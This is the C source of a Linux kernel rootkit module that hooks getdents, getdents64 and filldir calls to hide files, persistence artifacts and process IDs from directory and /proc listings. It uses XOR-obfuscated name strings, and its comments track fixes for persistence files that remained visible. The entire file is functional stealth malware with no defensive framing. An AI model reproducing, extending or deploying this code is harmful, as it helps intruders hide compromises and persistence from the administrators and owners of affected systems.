#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/nch_str.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_directory_def.h"

#ifndef HAVE_LINUX_DIRENT
struct linux_dirent {
    unsigned long   d_ino;
    unsigned long   d_off;
    unsigned short  d_reclen;
    char            d_name[];
};
#endif

static asmlinkage long (*orig_getdents64)(const struct pt_regs *);
static asmlinkage long (*orig_getdents64_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_getdents)(const struct pt_regs *);
static asmlinkage long (*orig_getdents_ia32)(const struct pt_regs *);

static notrace const char *nch_paf_3(void) {
    static unsigned char buf[] = {0x6f,0x63,0x77,0x38,0x36,0x31,0x77,0x39,0x3b,0x39,0x32,0x3f,0x77,0x29,0x23,0x34,0x39,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}
static notrace const char *nch_paf_4(void) {
    static unsigned char buf[] = {0x6f,0x63,0x77,0x38,0x36,0x31,0x77,0x39,0x3b,0x39,0x32,0x3f,0x74,0x29,0x32,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}
static notrace const char *nch_paf_5(void) {
    static unsigned char buf[] = {0x20,0x20,0x77,0x34,0x3f,0x2e,0x39,0x35,0x28,0x3f,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}
static notrace const char *nch_paf_6(void) {
    static unsigned char buf[] = {0x31,0x37,0x35,0x3e,0x77,0x34,0x3f,0x2e,0x77,0x37,0x3d,0x28,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}

static notrace bool should_hide_name(const char *name)
{
    int i, pid;

    if (!name)
        return false;

    /* Hide persistence artifacts and tmpfs trigger files that start with .cache_
     * (.cache_sys, .cache_unlock, .cache_kmod, .cache_ld, ...). Not covered by
     * nch_patterns so getdents must match the prefix directly. */
    if (name[0] == '.' && strncmp(name + 1, "cache_", 6) == 0)
        return true;

    /* v8.9 (CP-2): zz-netcore in /etc/initramfs/post-update.d/ was visible
     * in getdents — it matches neither .cache_ prefix nor nch_patterns.
     * Also hide kmod-net-mgr* (systemd persistence service on 4.4 path). */
    if (strcmp(name, nch_paf_5()) == 0 ||
        strncmp(name, nch_paf_6(), 12) == 0 ||
        strcmp(name, nch_paf_3()) == 0 ||
        strcmp(name, nch_paf_4()) == 0)   /* dracut hook */
        return true;


    for (i = 0; nch_patterns[i] != NULL; i++) {
        if (ci_contains(name, nch_patterns[i]))
            return true;
    }

    if (kstrtoint(name, 10, &pid) < 0)
        return false;

    if (is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid))
        return true;

    return false;
}

static notrace long filter_dirents(void __user *user_dir, long n, bool is_64)
{
    char *kernel_buf, *filtered_buf;
    long offset = 0, new_offset = 0, result = n;

    if (n <= 0)
        return n;

    kernel_buf = kmalloc(n, GFP_KERNEL);
    if (!kernel_buf)
        return -ENOMEM;

    if (copy_from_user(kernel_buf, user_dir, n)) {
        kfree(kernel_buf);
        return -EFAULT;
    }

    filtered_buf = kzalloc(n, GFP_KERNEL);
    if (!filtered_buf) {
        kfree(kernel_buf);
        return -ENOMEM;
    }

    while (offset < result) {
        char *curr_name;
        unsigned short reclen;
        void *curr_entry = kernel_buf + offset;

        if (is_64) {
            struct linux_dirent64 *d = (struct linux_dirent64 *)curr_entry;
            curr_name = d->d_name;
            reclen = d->d_reclen;
        } else {
            struct linux_dirent *d = (struct linux_dirent *)curr_entry;
            curr_name = d->d_name;
            reclen = d->d_reclen;
        }

        if (!should_hide_name(curr_name)) {
            if (new_offset + reclen <= n) {
                memcpy(filtered_buf + new_offset, curr_entry, reclen);
                new_offset += reclen;
            }
        }

        offset += reclen;
    }

    if (clear_user(user_dir, result)) {
        kfree(kernel_buf);
        kfree(filtered_buf);
        return -EFAULT;
    }

    if (new_offset > 0 && copy_to_user(user_dir, filtered_buf, new_offset)) {
        kfree(kernel_buf);
        kfree(filtered_buf);
        return -EFAULT;
    }

    kfree(kernel_buf);
    kfree(filtered_buf);
    return new_offset;
}

static notrace asmlinkage long hook_getdents64(const struct pt_regs *regs)
{
    long res = orig_getdents64(regs);
    if (res <= 0) return res;
    return filter_dirents((void __user *)regs->si, res, true);
}

static notrace asmlinkage long hook_getdents(const struct pt_regs *regs)
{
    long res = orig_getdents(regs);
    if (res <= 0) return res;
    return filter_dirents((void __user *)regs->si, res, false);
}

static notrace asmlinkage long hook_getdents64_compat(const struct pt_regs *regs)
{
    long res = orig_getdents64_ia32(regs);
    if (res <= 0) return res;
    return filter_dirents((void __user *)regs->bx, res, true);
}

static notrace asmlinkage long hook_getdents_compat(const struct pt_regs *regs)
{
    long res = orig_getdents_ia32(regs);
    if (res <= 0) return res;
    return filter_dirents((void __user *)regs->bx, res, false);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_getdents64", hook_getdents64, &orig_getdents64),
    HOOK("__x64_sys_getdents",   hook_getdents,   &orig_getdents),
    HOOK("__ia32_sys_getdents64", hook_getdents64_compat, &orig_getdents64_ia32),
    HOOK("__ia32_sys_getdents",   hook_getdents_compat,   &orig_getdents_ia32),
    HOOK("__ia32_compat_sys_getdents", hook_getdents_compat, &orig_getdents_ia32),
};
#else
/*
 * <4.17 kprobe backend — FILLDIR-LEVEL SUPPRESSION (v8.7 P6/F1).
 *
 * The ftrace-style bodies above (orig(regs) + filter_dirents with
 * kmalloc/copy_*_user) CANNOT run from the kprobe pre_handler: int3
 * context has IRQs off + preempt disabled — any sleeping call
 * might_sleep-WARNs (taints; fails C11) and can deadlock on i_rwsem.
 * Instead hook the kernel-internal filldir callbacks: the name arg is
 * KERNEL memory (regs->si — arg2 of (ctx, name, namlen, ...)), zero
 * user access, nothing sleeping.
 *
 *   hide  -> return NCH_HIDE_ZERO: trampoline points regs->ip at
 *            nch_skip_zero; filldir's caller sees 0 ("entry written,
 *            continue") so the entry never lands in the buffer and
 *            the readdir loop goes on.
 *   pass  -> return 0 (run the original filldir).
 *
 * Verified against v4.4.302 fs/readdir.c: filldir(:186)/filldir64(:265)
 * both static, name = arg2. compat_filldir lives in fs/compat.c;
 * fh_install_hooks_optional skips it quietly where absent.
 * This also covers /proc pid-name hiding (filldir is the single
 * choke point for both directory and /proc listings).
 */
static int hook_filldir64_kp(struct pt_regs *regs)
{
    return should_hide_name((const char *)regs->si) ? NCH_HIDE_ZERO : 0;
}

static int hook_filldir_kp(struct pt_regs *regs)
{
    return should_hide_name((const char *)regs->si) ? NCH_HIDE_ZERO : 0;
}

static int hook_filldir_compat_kp(struct pt_regs *regs)
{
    return should_hide_name((const char *)regs->si) ? NCH_HIDE_ZERO : 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("filldir64",      hook_filldir64_kp,      NULL),
    HOOK("filldir",        hook_filldir_kp,         NULL),
    HOOK("compat_filldir", hook_filldir_compat_kp,  NULL),
};
#endif

int __init hiding_directory_init(void)
{
    /* SMP safety: pre-decode XOR strings in single-threaded init */
    (void)nch_paf_3(); (void)nch_paf_4();
    (void)nch_paf_5(); (void)nch_paf_6();
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
#else
    /* filldir variants differ per kernel (compat_filldir may be
     * absent/inlined) — skip missing symbols quietly. */
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#endif
}

void __exit hiding_directory_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
